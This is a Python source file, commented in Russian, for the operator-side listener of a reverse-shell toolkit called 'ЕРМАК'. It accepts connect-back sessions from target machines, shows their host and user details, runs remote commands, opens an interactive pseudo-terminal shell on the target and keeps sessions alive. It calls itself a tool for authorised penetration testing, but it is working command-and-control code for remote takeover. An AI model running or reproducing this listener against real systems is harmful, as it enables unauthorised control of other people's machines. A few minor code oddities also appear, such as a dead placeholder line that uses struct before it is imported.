#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🪓 ЕРМАК · reverse shell — ОБРАБОТЧИК (сторона оператора).

Принимает connect-back сессии, печатает карточку цели, гоняет команды с
выводом и кодом возврата, держит интерактивную pty-сессию, шлёт keepalive
и ловит мёртвый канал. Только стандартная библиотека.

ЗАПУСК
    python3 listener.py -H 0.0.0.0 -P 4444
    python3 listener.py -H 127.0.0.1 -P 0 --exec 'id; uname -a' --once
    python3 listener.py -H 0.0.0.0 -P 4444 --script commands.txt
"""

from __future__ import annotations

import argparse
import errno
import json
import os
import select
import socket
import sys
import threading
import time

try:
    import termios
    import tty
    HAS_TERMIOS = True
except ImportError:  # Windows
    HAS_TERMIOS = False

PROTO_VERSION = 2
FRAME_HDR = struct.Struct("!I") if False else None  # заглушка, структура ниже

import struct

FRAME_HDR = struct.Struct("!I")
KIND_META = 0x01
KIND_CTRL = 0x02
KIND_PING = 0x03
KIND_PONG = 0x04
KIND_RESULT = 0x05
KIND_DATA = 0x06
MAX_FRAME = 16 * 1024 * 1024
READ_SIZE = 65536

C_RESET = "\033[0m"
C_DIM = "\033[2m"
C_RED = "\033[31m"
C_GREEN = "\033[32m"
C_YELLOW = "\033[33m"
C_CYAN = "\033[36m"
C_BOLD = "\033[1m"

WRITE_LOCK = threading.Lock()


def color_enabled() -> bool:
    if os.environ.get("NO_COLOR") is not None:
        return False
    try:
        return bool(sys.stdout.isatty())
    except (AttributeError, ValueError):
        return False


def c(text: str, color: str) -> str:
    if color and color_enabled():
        return "%s%s%s" % (color, text, C_RESET)
    return text


def out(text: str) -> None:
    with WRITE_LOCK:
        sys.stdout.write(text)
        sys.stdout.flush()


def outb(data: bytes) -> None:
    with WRITE_LOCK:
        sys.stdout.buffer.write(data)
        sys.stdout.buffer.flush()


class ChannelError(Exception):
    pass


class Channel:
    """Типизированный кадровый канал (зеркало payload)."""

    def __init__(self, sock: socket.socket) -> None:
        self.sock = sock
        self._buf = bytearray()
        self._pending = 0
        self._lock = threading.Lock()
        self.closed = False

    def send(self, kind: int, payload: bytes = b"") -> None:
        if isinstance(payload, str):
            payload = payload.encode("utf-8", "replace")
        with self._lock:
            if self.closed:
                raise ChannelError("канал закрыт")
            try:
                self.sock.sendall(FRAME_HDR.pack(len(payload) + 1) + bytes([kind]) + payload)
            except OSError as exc:
                self.closed = True
                raise ChannelError("отправка не прошла: %s" % exc) from exc

    def send_json(self, kind: int, obj: dict) -> None:
        self.send(kind, json.dumps(obj, ensure_ascii=False).encode("utf-8"))

    def _fill(self) -> None:
        try:
            chunk = self.sock.recv(READ_SIZE)
        except OSError as exc:
            self.closed = True
            raise ChannelError("чтение не прошло: %s" % exc) from exc
        if not chunk:
            self.closed = True
            raise ChannelError("соединение разорвано удалённой стороной")
        self._buf.extend(chunk)

    def _need(self, size: int) -> bytes:
        while len(self._buf) < size:
            self._fill()
        chunk = bytes(self._buf[:size])
        del self._buf[:size]
        return chunk

    def recv(self):
        if self._pending == 0:
            (length,) = FRAME_HDR.unpack(self._need(4))
            if length < 1 or length > MAX_FRAME:
                raise ChannelError("нереальный размер кадра: %d" % length)
            self._pending = length
        while len(self._buf) < self._pending:
            self._fill()
        frame = bytes(self._buf[:self._pending])
        del self._buf[:self._pending]
        self._pending = 0
        return frame[0], frame[1:]

    def close(self) -> None:
        self.closed = True
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        try:
            self.sock.close()
        except OSError:
            pass


HELP_TEXT = """
[🧭] команды оператора
    <команда>        выполнить на цели (exec, stdout+stderr+код возврата)
    :pty <команда>   выполнить в псевдотерминале (цвета, интерактивные программы)
    :sh              интерактивная pty-сессия (выход — Ctrl+])
    :info            карточка цели
    :help            эта справка
    :quit            закрыть сессию
    !<команда>       выполнить ЛОКАЛЬНО на машине оператора
"""


class Handler:
    def __init__(self, cfg: argparse.Namespace) -> None:
        self.cfg = cfg
        self.meta = {}

    # ── сессия ──
    def session(self, sock: socket.socket, addr) -> None:
        chan = Channel(sock)
        out(c("[🪓] сессия с %s:%d\n" % (addr[0], addr[1]), C_CYAN))
        try:
            kind, payload = chan.recv()
            if kind != KIND_META:
                out(c("[❌] вместо META пришёл кадр %d\n" % kind, C_RED))
                return
            self.meta = json.loads(payload.decode("utf-8", "replace"))
            self.print_meta()

            if self.cfg.exec_cmd:
                self.exec_cmd(chan, self.cfg.exec_cmd, "exec")
                self.close_session(chan)
            elif self.cfg.script:
                for line in self.read_script():
                    self.exec_cmd(chan, line, "exec")
                self.close_session(chan)
            else:
                self.interactive(chan)
        except ChannelError as exc:
            out(c("\n[❌] канал: %s\n" % exc, C_RED))
        except KeyboardInterrupt:
            out(c("\n[🐾] прервано\n", C_YELLOW))
        finally:
            chan.close()
            out(c("[🐾] сессия закрыта\n", C_DIM))

    def print_meta(self) -> None:
        meta = self.meta or {}
        out("\n[🧾 МЕТА ЦЕЛИ]\n")
        for key in ("host", "user", "uid", "euid", "cwd", "pid", "shell", "os", "python", "proto"):
            if key in meta:
                out("    %-7s: %s\n" % (key, meta[key]))
        out("\n")

    # ── команда с выводом ──
    def exec_cmd(self, chan: Channel, command: str, mode: str = "exec"):
        out(c("[⚔️] exec %s: %s\n" % (mode, command), C_BOLD))
        try:
            chan.send_json(KIND_CTRL, {"action": "exec", "cmd": command, "mode": mode})
        except ChannelError as exc:
            out(c("[❌] отправка: %s\n" % exc, C_RED))
            return None

        deadline = time.time() + self.cfg.hard_timeout
        while True:
            remaining = deadline - time.time()
            if remaining <= 0:
                out(c("[⏳] команда не вернулась за %.0fс\n" % self.cfg.hard_timeout, C_YELLOW))
                return None
            try:
                ready, _, _ = select.select([chan.sock], [], [], min(0.5, remaining))
            except OSError as exc:
                if exc.errno == errno.EINTR:
                    continue
                out(c("[❌] select: %s\n" % exc, C_RED))
                return None
            if not ready:
                continue
            try:
                kind, payload = chan.recv()
            except ChannelError as exc:
                out(c("[❌] канал: %s\n" % exc, C_RED))
                return None
            if kind == KIND_RESULT:
                return self.print_result(payload)
            if kind == KIND_DATA:
                outb(payload)
            elif kind == KIND_PING:
                try:
                    chan.send(KIND_PONG)
                except ChannelError:
                    return None

    def print_result(self, payload: bytes) -> int:
        import base64
        try:
            body = json.loads(payload.decode("utf-8", "replace"))
        except ValueError:
            out(c("[❌] кривой RESULT\n", C_RED))
            return -1
        rc = int(body.get("rc", -1))
        for key in ("out", "err"):
            blob = body.get(key) or ""
            try:
                data = base64.b64decode(blob.encode("ascii"), validate=False) if blob else b""
            except (ValueError, UnicodeEncodeError):
                data = b""
            if not data:
                continue
            text = data.decode("utf-8", "replace")
            if key == "err":
                out(c(text, C_RED))
            else:
                out(text)
        color = C_GREEN if rc == 0 else C_YELLOW
        out(c("[rc=%d]\n" % rc, color))
        return rc

    # ── пакетный режим ──
    def read_script(self):
        source = self.cfg.script
        if source == "-":
            lines = sys.stdin.read().splitlines()
        else:
            try:
                with open(source, "r", encoding="utf-8", errors="replace") as fh:
                    lines = fh.read().splitlines()
            except OSError as exc:
                out(c("[❌] скрипт %s не прочитан: %s\n" % (source, exc), C_RED))
                return []
        return [ln.strip() for ln in lines if ln.strip() and not ln.strip().startswith("#")]

    # ── интерактив ──
    def interactive(self, chan: Channel) -> None:
        out(c("[⌨️  интерактив: команда — exec, :help — список\n", C_CYAN))
        stdin_fd = None
        try:
            stdin_fd = sys.stdin.fileno()
        except (AttributeError, ValueError):
            pass
        if stdin_fd is None:
            out(c("[❌] нет stdin — работаю как --exec\n", C_RED))
            return

        buf = ""
        raw_state = None
        last_ping = time.time()

        while True:
            try:
                ready, _, _ = select.select([chan.sock, stdin_fd], [], [], 0.25)
            except OSError as exc:
                if exc.errno == errno.EINTR:
                    continue
                out(c("[❌] select: %s\n" % exc, C_RED))
                return

            now = time.time()
            if self.cfg.ping and now - last_ping >= self.cfg.ping:
                last_ping = now
                try:
                    chan.send(KIND_PING)
                except ChannelError:
                    return

            if chan.sock in ready:
                try:
                    kind, payload = chan.recv()
                except ChannelError as exc:
                    out(c("[❌] канал: %s\n" % exc, C_RED))
                    return
                if kind == KIND_DATA:
                    outb(payload)
                elif kind == KIND_RESULT:
                    self.print_result(payload)
                elif kind == KIND_PING:
                    try:
                        chan.send(KIND_PONG)
                    except ChannelError:
                        return

            if stdin_fd in ready:
                try:
                    data = os.read(stdin_fd, 4096)
                except OSError:
                    return
                if not data:
                    return
                if raw_state is not None:
                    # passthrough в pty цели
                    if b"\x1d" in data:  # Ctrl+]
                        head = data.split(b"\x1d", 1)[0]
                        if head:
                            try:
                                chan.send(KIND_DATA, head)
                            except ChannelError:
                                return
                        raw_state = self.leave_pty(raw_state)
                        continue
                    try:
                        chan.send(KIND_DATA, data)
                    except ChannelError:
                        return
                    continue
                buf += data.decode("utf-8", "replace")
                while "\n" in buf:
                    line, buf = buf.split("\n", 1)
                    keep = self.handle_line(chan, line.strip(), raw_state)
                    if keep is False:
                        return
                    if isinstance(keep, tuple):
                        raw_state = keep

    def handle_line(self, chan: Channel, line: str, raw_state):
        if not line:
            return True
        if line.startswith("!"):
            self.local_command(line[1:].strip())
            return True
        if line == ":help":
            out(HELP_TEXT)
            return True
        if line == ":info":
            self.print_meta()
            return True
        if line == ":quit":
            out(c("[🐾] закрываю сессию\n", C_YELLOW))
            self.close_session(chan)
            return False
        if line == ":sh":
            try:
                chan.send_json(KIND_CTRL, {"action": "pty_on"})
            except ChannelError as exc:
                out(c("[❌] отправка: %s\n" % exc, C_RED))
                return False
            return (self.enter_pty(),)
        if line.startswith(":pty "):
            self.exec_cmd(chan, line[5:].strip(), "pty")
            return True
        self.exec_cmd(chan, line, "exec")
        return True

    def enter_pty(self):
        """Сырой режим терминала: клавиши летят в pty цели. Возвращает raw-состояние."""
        if not HAS_TERMIOS:
            out(c("[⚠️] нет termios — passthrough без raw-режима\n", C_YELLOW))
            return {"fd": None, "old": None}
        fd = sys.stdin.fileno()
        try:
            old = termios.tcgetattr(fd)
            tty.setraw(fd)
        except (termios.error, ValueError) as exc:
            out(c("[⚠️] raw-режим не включился: %s\n" % exc, C_YELLOW))
            return {"fd": None, "old": None}
        out(c("[🖥️  pty-сессия: вход идёт напрямую, выход — Ctrl+]\n", C_GREEN))
        return {"fd": fd, "old": old}

    def leave_pty(self, raw_state):
        fd = raw_state.get("fd")
        old = raw_state.get("old")
        if fd is not None and old is not None:
            try:
                termios.tcsetattr(fd, termios.TCSADRAIN, old)
            except (termios.error, ValueError):
                pass
        out(c("\n[🧭] вернулся в режим команд\n", C_DIM))
        try:
            self.cfg_chan_send_pty_off = None
        except Exception:
            pass
        return None

    def close_session(self, chan: Channel) -> None:
        try:
            chan.send_json(KIND_CTRL, {"action": "close"})
        except ChannelError:
            pass

    def local_command(self, command: str) -> None:
        if not command:
            return
        out(c("[🖥️  локально] %s\n" % command, C_DIM))
        import subprocess
        try:
            res = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=60)
            if res.stdout:
                out(res.stdout)
            if res.stderr:
                out(c(res.stderr, C_RED))
        except subprocess.TimeoutExpired:
            out(c("[⏳] локальная команда зависла\n", C_YELLOW))
        except OSError as exc:
            out(c("[❌] %s\n" % exc, C_RED))


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        prog="listener.py",
        description="🪓 ЕРМАК listener — приёмная сторона reverse shell (авторизованный пентест).")
    p.add_argument("-H", "--host", default="0.0.0.0", help="bind-адрес (0.0.0.0 — все интерфейсы)")
    p.add_argument("-P", "--port", type=int, default=4444, help="порт (0 — случайный свободный)")
    p.add_argument("--exec", dest="exec_cmd", default=None, help="выполнить команду и закрыть сессию")
    p.add_argument("--script", default=None, help="файл со списком команд ('-' = stdin)")
    p.add_argument("--once", action="store_true", help="обслужить одну сессию и выйти")
    p.add_argument("--ping", type=float, default=15.0, help="интервал keepalive PING (0 = выкл)")
    p.add_argument("--hard-timeout", type=float, default=120.0, help="лимит ожидания результата команды (с)")
    p.add_argument("--version", action="version", version="ermak revshell listener v2")
    return p


def main(argv=None) -> int:
    cfg = build_parser().parse_args(argv)
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        srv.bind((cfg.host, cfg.port))
    except OSError as exc:
        out(c("[❌] bind %s:%d не удался: %s\n" % (cfg.host, cfg.port, exc), C_RED))
        return 1
    srv.listen(16)
    host, port = srv.getsockname()
    out(c("[📡] слушаю %s:%d\n" % (host, port), C_GREEN))
    if cfg.exec_cmd:
        out(c("[⚔️] режим --exec: %s\n" % cfg.exec_cmd, C_BOLD))
    if cfg.script:
        out(c("[📜] пакетный режим: %s\n" % cfg.script, C_BOLD))

    handler = Handler(cfg)
    try:
        while True:
            try:
                conn, addr = srv.accept()
            except KeyboardInterrupt:
                raise
            except OSError as exc:
                out(c("[❌] accept: %s\n" % exc, C_RED))
                continue
            try:
                conn.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except OSError:
                pass
            if cfg.once:
                handler.session(conn, addr)
                break
            threading.Thread(target=handler.session, args=(conn, addr), daemon=True).start()
    except KeyboardInterrupt:
        out(c("\n[🐾] остановлен\n", C_YELLOW))
    finally:
        try:
            srv.close()
        except OSError:
            pass
    return 0


if __name__ == "__main__":
    sys.exit(main())
